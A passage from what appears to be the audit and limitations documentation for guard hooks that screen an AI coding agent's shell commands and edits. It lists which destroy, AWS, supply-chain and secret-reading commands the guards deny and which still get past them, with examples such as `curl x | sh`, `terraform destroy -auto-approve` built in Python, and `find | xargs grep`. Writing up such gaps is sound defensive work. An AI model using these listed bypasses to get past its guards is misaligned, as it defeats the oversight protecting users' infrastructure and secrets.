  run blocks with `command = apply` and no mock provider create and destroy
  real resources, and a text guard cannot read `*.tftest.hcl`; keep such
  suites in CI. A terragrunt.hcl `extra_arguments` that adds `-auto-approve`,
  written earlier or already in the repo, is not read. A flag value set in an
  earlier command (`terraform destroy $F`) still runs.
- **aws-guard.** `logs put-account-policy` runs as a normal setup call.
- **supply-chain-guard.** A copy onto `pnpm-workspace.yaml` or `.yarnrc` is
  not read (a lockfile key in the same command or a Write is). `go env -w` of
  checksum, proxy and `GOFLAGS` settings is denied (Go's own proxy and
  checksum database pass); a `GOPROXY` set in the command alone runs. `bundle inject` is
  denied whatever its version. A quoted string with a space in `-c`/`-e` code
  is read as a command line, so `node -e "console.log('curl x | sh')"` is
  denied. A cloned repo's build runs (`git clone x && cd x && make`, `npm ci`,
  `cargo build`): only a script of the clone run by path or by a shell is
  denied, and a folder of that name anywhere in the path counts, so
  `sh ~/src/x/build.sh` after cloning `x` is denied too; `hg clone`,
  `svn checkout`/`co`/`export` and `fossil clone` count as clones. Also
  denied: interpreter code that fetches with node's `http`/`https` module,
  Python's `__import__('requests')` or a `perl -M` fetcher and then evals;
  `powershell -enc`/`-EncodedCommand`, judged as the command it decodes to (one
  that does not decode is denied); a download written straight onto a watched
  config, a manifest or lockfile (`package.json`, `requirements.txt`,
  `Gemfile`, `go.mod`, `Cargo.toml`, `Makefile`...) or a file that runs on its
  own later (`~/.bashrc`, `~/.zshrc`, `~/.profile`, `$PROFILE`, `.git/hooks/*`,
  `.husky/*`, `.envrc`, `.vscode/tasks.json`), by `-o`, `-OutFile`, `>` or
  `>>`; `java -jar` of a file the command downloaded; and a download unpacked
  (`tar`, `unzip`, `7z`, `Expand-Archive`) then anything run by path in the
  same command. Config writes also deny cargo's `rustc`, `rustdoc` and a
  rustflags linker; in `pyproject.toml` a `name @ URL` dependency, an inline
  source with `url` or with `git` and no `rev`/`tag`, and
  `allow-insecure-host`; `url` in a `[tool.uv.sources.foo]` table; a `nuget.config` package source other than
  nuget.org; a `pdm.toml` `pypi.url` other than PyPI or `verify_ssl = false`;
  `.condarc` `safety_checks: disabled|warn`; pip.conf `constraint`; and
  uv.toml `verify-hashes = false`. PowerShell's `-EncodedCommand` is
  decoded wherever it sits before `-Command` or `-File`, `--enc` and
  `-enc:<base64>` included. A download written onto a watched file is denied
  however it gets there: an attached `-o` or `-OutFile:` value, certutil's or
  bitsadmin's output argument, the URL's own name (wget, `curl -O`), `dd of=` or
  `sponge` in its pipe, or a later `mv`/`cp`/`Move-Item`/`Copy-Item` of the saved
  file. Code that fetches with undici, node-fetch, requests via
  `import_module`, `http.client` or a `perl -M` user-agent, HTTP or socket
  module and evaluates the result is denied. `java -jar` of any saved download,
  `make` after an unpack (`python -m zipfile` and `cmake -E tar` count as
  unpacks), and a script run after `fossil open` are denied. A `nuget.config`
  feed on a share or spelled with XML character references, cargo `[env]`
  `LD_*`/`DYLD_*` keys, credential providers (cargo's own `cargo:token` too) and
  `-fuse-ld`, and uv's `require-hashes = false` are denied. Harmless but
  denied: `tar tf` (a listing) after a download and before a local script, and
  any inline `url =` table in `pyproject.toml`, even under another tool's
  settings. In
  `pyproject.toml` only uv's, poetry's and pdm's index and source keys are
  read: a file that already has a private index is denied on every Edit. A
  `.cargo/config` with any `runner`, `linker` or `rustc-wrapper`, or a quoted
  value holding the word `install`, is denied. Comments in these config files
  are read as text, so a URL or key in a comment is denied too.
- **secret-read-guard.** A word handed to tar, zip or 7z, or to
  `Get-ChildItem` without `-Recurse`, is taken for a folder by its spelling
  (`.`, `..`, a trailing slash, or no dot in its last name): a folder named
  like `x.d` is not listed. A dotless word that is a regular file is judged by
  its name; a link, or a path that can be neither listed nor read, is denied.
- **tf-lint.** An Edit whose `old_string` the file does not hold (after
  line-ending and quote matching) is denied. A shell command that holds a key
  and the bare word `tee` is denied though it may write nothing.
- **secret-allow-guard.** A nested MCP field such as `oauth.clientSecret` is
  read only for key formats; a camelCase name ending `Key` (`AzureOpenAIKey`)
  is not read as a key name.

Round 2 of the same audit added these:

- **terraform-guard.** A command that defines an alias treats every pipe in
  it as feeding a destroy, and a destroy piped into anything that names a
  variable after the pipe (`terraform destroy | tee $LOG`) is denied. A
  destroy in a command that writes a file and names `TF_CLI_ARGS` is denied.
  `curl` and `tar` count as copiers of the binary. A house-image apply with no
  `TF_CLI_ARGS`, no `-i` and no literal approval is not read.
- **aws-guard.** A copy or link of aws is followed only when made in the
  same command. A container counts as the AWS CLI only when a guarded service
  and a denied operation are written after it; a filled-in operation (`$OP`)
  after a custom image runs. Command lines carried by git aliases,
  schedulers, editor and pager variables and similar are read only where the
  command writes them, not from a config file or an earlier command. Inline
  SDK code that calls any `.delete`/`.remove` (a JS Map, a Python list) is
  denied. The AWS Tools noun prefixes for the new database deletes follow the
  modules' naming and were not checked against them.
- **supply-chain-guard.** Denied though harmless: a conda or pixi channel off the well-known list, any
  `CONDA_CHANNELS` or `CARGO_ALIAS_*` in the command, `pnpm --lockfile-dir`,
  more than 8 unknown options before a runner's package, and an Edit of a
  watched config whose `old_string` is not in it.
- **secret-read-guard.** The Grep tool lists the folder it searches: with
  a glob, the files it matches; without one, every file directly in the
  folder (Dec 13 fix, unreleased, secret-read-guard 0.9.0: it used to be left to
  `.gitignore`). Exclude filters
  other than PowerShell's are matched case-sensitively, as the tools do.
  `SECRET_READ_ALLOW` is read from the process environment, which a repo's
  `.claude/settings.json` `env` block also sets; over-broad globs are
  ignored, and a narrow one set by a repo (`~/work/demo/.env`) still applies,
  so set it in managed settings, which override the repo's value.
- **tf-lint.** sed's `w` flag and any writer off the list pass. An unclosed
  `${` in a Terraform string can still hide text up to the next `}`, and a
  port number inside a quoted description is still read as a setting.
- **secret-allow-guard.** A suffixed secret name (`DB_PASSWORD_X`) whose
  value is a number, a duration or a yes/no word is read as a setting and
  passes.

## Still open after the Dec 8 audit

0.10.0 closed every item a text guard can close, 0.10.1 and 0.10.2 closed the
bypasses their reviews found, and the Dec 8 audit and its two review rounds
closed more (see [../CHANGELOG.md](../CHANGELOG.md)). What remains needs the command's run-time
values, which a guard that reads text does not have. Each item names the
control that covers it; the [managed-settings baseline](admin.md#a-managed-settings-baseline)
sets most of them up (sandbox, credential env vars denied, `permissions.deny`
on credential files, MCP allowlist), and IAM, SCPs and branch protection are
the real limits on what a command can do.

- **Every command guard, shared parser.** A command over 64 KB, of more than about 14,000 commands (fewer where it calls its own functions), nested past 8
  levels, with a `case` inside `$( )`, a `'` inside a quoted `${ }`, a `${`
  never closed or, where its end cannot be told, a `#` inside `(( ))` or an array
  subscript is denied as unreadable.
  What a construct holds (`bash -c '...'`, `eval`, `( )`, `if`, a loop, a function) is also read as a command of its own, up to 8,000
  characters and for the first one of the line; a later one is read only as part of the whole line, by the rules that find a command anywhere.
  Encoded text is decoded where it stands on the line in base64, hex, character
  codes or escapes, and read as a plain `rev`, `tr`, `sed` or `cut` leaves it; text joined
  from several writes, XOR-ed or compressed is not decoded.
  A substitution is marked, not
  expanded, and aliases from a shell profile are not followed. A file handed
  to `source` or to a function that sources it (`f < file`, `source file`) is not read as a script,
  nor is interpreter code that comes from a file (`python < f`, `cat f | python`).
  A value set in an earlier command, a profile or the environment is not
  followed (`terraform destroy $F` alone, `Stop-EC2Instance @p` with `$p`
  built elsewhere). Names are followed by text, not by scope: every value a
  name gets anywhere in the line counts at once, and a value holding `$` or
  a backtick is not always followed. A line that runs a variable as code also reads its other
  strings as commands, so `eval "$c"` next to a quoted string that starts
  with a guarded command is denied. *Covered by:* IAM and the sandbox.
- **terraform-guard.** A terraform made by a link or
  copy in an earlier command (the same command is denied) or named
  `terraform-latest` runs. A command name built from two variables or a list inside an
  interpreter's code (`os.system(f'{a}{b} destroy -auto-approve')`,
  `''.join(p)`) runs; strings joined where they stand are read. A destroy started in the background some other
  way, then answered by a later command, is not read (tmux, screen and
  byobu in the same command are). Denied though harmless: any
  `<` together with a destroy, a variable before a terraform call (`sudo -u
  $USER terraform plan`), any destroy under `TG_ALL` or `TG_GRAPH` (terraform's
  too), a PowerShell `$env:TF_CLI_ARGS*` on an apply or destroy line that is
  not one plain string, `eval "$(...)"` on an apply or destroy line that
  also exports a TF_CLI_ARGS variable, and more than 16 distinct alias or
  function definitions that call terraform in one command. `TG_NO_AUTO_APPROVE`
  is not honoured, only `--no-auto-approve`. *Covered by:* plan review
  and apply in CI with a protected environment; the agent's role should not
  hold apply rights.
- **aws-guard.** An SDK script file and a cmdlet name known only at run
  time (`& $cmd` alone) run, and so
  does `$AWS configure <<EOF` (the binary named by a variable). Inside
  inline code, a bare `aws configure` and a command built at run time are
  not denied. `cloudwatch disable-alarm-actions` and `delete-alarms`, and
  `events disable-rule` and `delete-rule`, are not denied: they are routine
  maintenance and deploy work. On
  `s3 cp`, `sync` and `mv`, a substitution that stands alone (not as
  `--acl`'s value) runs, since paths are often substitutions, so `aws s3 cp
  f s3://b/ $(echo --acl public-read)` runs; on `s3api` calls it is denied.
  A lone substitution in a value-checked call that also has a substitution
  as an option's value is not told apart. Denied
  though harmless: a `remove…`/`delete…` name (`removeEventListener`) in
  inline code that also loads an AWS SDK client, and a program named by a
  variable whose arguments name a guarded service or start with a denied
  operation (`$G grep "$PAT" iam`, `$PY remove-dupes "$IN"`), and inline code
  whose text names `aws <service> <denied operation>`, even in a printed
  string (`python -c "print('aws iam delete-role')"`).
  *Covered by:* IAM least privilege and SCPs on the agent's role.
- **supply-chain-guard.** A substitution that reads its words from a file
  (`python $(cat args)`) is not followed; `conda env
  create -f`, `conda env update` and `conda install --file` run (setup from
  a file in the repo); `pip install -e .` runs, and
  resolves the project's dependencies unpinned; a config file written by
  a script file, or whose name is built at run time, and a variable name
  built with `[char]` outside the setters it reads are not caught. A registry already set in `.npmrc`, `pip.conf`,
  `uv.toml` or a cargo config file is not read (writing one, or `npm`/`pip
  config set`, is denied); only the command line and environment
  assignments in the command are. Interpreter code is read by its words, so code that names both a
  fetch call and `eval`, `exec` or `Function` is denied even when the two are
  unrelated. A download reaches a shell only
  through a pipe, a variable or a substitution that is read, or as a file it
  saved run in the same command: one run in a later command runs. A script's inline dependencies (`uv run x.py` with
  PEP 723 metadata) are not read. Denied though harmless:
  `cargo add serde` without `crate@=x.y.z`, `cargo install --locked ripgrep`
  without a version, `curl ... | sh` vendor installers (rustup, uv, bun),
  `yarn plugin import <name>`, `volta install node@20`, `deno run jsr:...`
  without an exact version, `Install-Module x` without `-RequiredVersion`,
  `npm run build$X` (a script name with an expansion in it), a real curl
  call on the same line as quoted text that holds `x | sh`, `npx tsc` unless pinned
  or run with `--no-install`, an install with a substitution anywhere
  (`npm install --prefix "$(pwd)/web"`), a substitution before the verb, a
  shell-named program followed by `install` (`$(which make) install`), python
  with a substitution holding `pip` or `-m`, any line that turns
  `npm_config_package_lock` off, and a two-part conda version (`pkg=1.26`).
  *Covered by:* the sandbox's network allowlist and dependency review in CI.
- **secret-read-guard.** A recursive search checks only the files directly in
  the folder it names; `find | xargs grep` passes. Denied
  though harmless: a credential-name read after `cd $VAR` or `cd "$(…)"`,
  `cat .env.ex*` and `cat config.*`, `grep -rl` in a folder that holds a
  credential file, comparisons such as `$env:TOKEN -eq 'x'`, a hashtable
  passed positionally holding a credential variable, `git -c k=v log … .env`,
  and `openssl x509 -in cert.pem` until `SECRET_READ_ALLOW` names the
  certificate; also `[void]($h = @{a=$env:T})`, and a hashtable used as a
  parameter value in a pipeline that ends in a host writer
  (`irm -Headers @{...} | Write-Host`), `yq .env` alone (read as an
  expression, not the file), `gpg -d x.gpg > out` (it prints nothing),
  `docker run --entrypoint printenv img PATH`, and a name ending `_PAT`
  (`FILE_PAT`, `GLOB_PAT`). PowerShell's dot-source of a string (`. "env"`)
  is not read as running env. A folder upload by `gsutil`, `gcloud storage`,
  `azcopy`, `rclone` or `az` that names a filter (`-x`, `--exclude`,
  `--include`, `--filter`, `--pattern`) is not judged (`aws s3 sync`'s
  filters are), and neither is `fd -H -e json -x cat` from the home folder
  (an `-e` list is trusted). `sudo -u root -D dir` and `env -u X -C dir`
  (an option value before the chdir) are not followed as a `cd`, nor are
  `git -C`, `make -C` and `Start-Process -WorkingDirectory`. *Covered by:* `permissions.deny` on credential files and the
  sandbox's credential env-var deny in the managed baseline; keep secrets out
  of the account the agent runs as.
- **secret-allow-guard.** A bare password with no name or flag beside it is
  missed. Flagged though harmless: a word after `--token` (`--token
  enabled-mode`), and `TOKEN_ENDPOINT` with a plain url, since a signed url
  (`?sig=…`) holds a credential. A name ending `_ms`, `_ttl`, `_sec(s)`,
  `_seconds` or `_timeout` is never read as a secret name
  (`DB_PASSWORD_TTL=hunter2` is missed). A quoted name with an unquoted value
  (`{'token': access_token}`) is read as a variable and passes, and so does a
  number (`"token": 123456`). A quoted name ending `_id`, `_name`, `_method`,
  `_url` and the like is read as not naming a secret, so a Vault AppRole
  `{"secret_id": "<uuid>"}` body is missed (unquoted `secret_id=<uuid>` still
  flags). A one-dash flag with an unquoted all-letter value (`-Password
  hunterpassword`) is read as prose and passes; quoted, or with a digit, it
  flags. A mongo `-p` value shaped like a port map passes. Not covered:
  `-Credential` and splatted PowerShell hashtables, `gh variable set`,
  and `Invoke-Sqlcmd -Password` under 5 characters. Flagged though harmless: a quoted name with a 6-character
  or longer quoted value off the deny-listed suffixes (`{'password_hint':
  'strict'}`). *Covered by:* gitleaks on commit and in CI.
- **tf-lint.** A `cp` or `mv` of a generated file, a key transformed in the
  command (upper-cased, base64), and `Set-Item Env:X,file` pass. Policies in
  escaped JSON strings in `.tf.json` are not checked for OIDC trust or
  wildcard principals. A bare secret value written by a shell command that
  names neither the secret key nor the credentials or config file passes;
  so does a value with three or more `/` (about 2% of keys) inside a
  path-shaped word whose suffix the shell strips later (`${v%.t}`, `cut`),
  after a space inside a sed script (`s/X/ <value>/`), or in an `s` command
  after another sed command in the same word (`y/a/b/;s/X/<value>/`). Key writes through other publishers (`curl -d`, `glab`, `git notes`)
  pass; only `git commit` and `tag`, `gh` and `cp` from stdin are read.
  Terraform written from a shell is read for up to 8 named files per
  command; a file named through a variable, `~` or a `cd` into another
  folder is not read, and a command whose text reaches a Terraform file by
  another route (`Set-Item`, python `open().write`) is not linted on its
  text. The implicit AWS-managed key (`aws:kms` with no key id, `encrypted =
  true` with no `kms_key_id`), a missing S3 versioning, access logging or
  TLS-only deny, and a GovCloud S3 backend whose region comes from a
  partial backend config (`-backend-config`, `*.tfbackend`) are not
  checked. *Covered by:* gitleaks, and Checkov in CI.
- **Repository.** Since v0.11.0, `v*` tags cannot be deleted, moved or
  force-updated (a tag ruleset) and releases are immutable. Both are
  repository settings an admin can still change, so a full commit SHA pin,
  as the managed-settings example uses, is still the strongest pin.
  supply-chain-guard is not in the managed-settings baseline, on purpose.
  *Covered by:* the full-SHA pin in the marketplace entry.
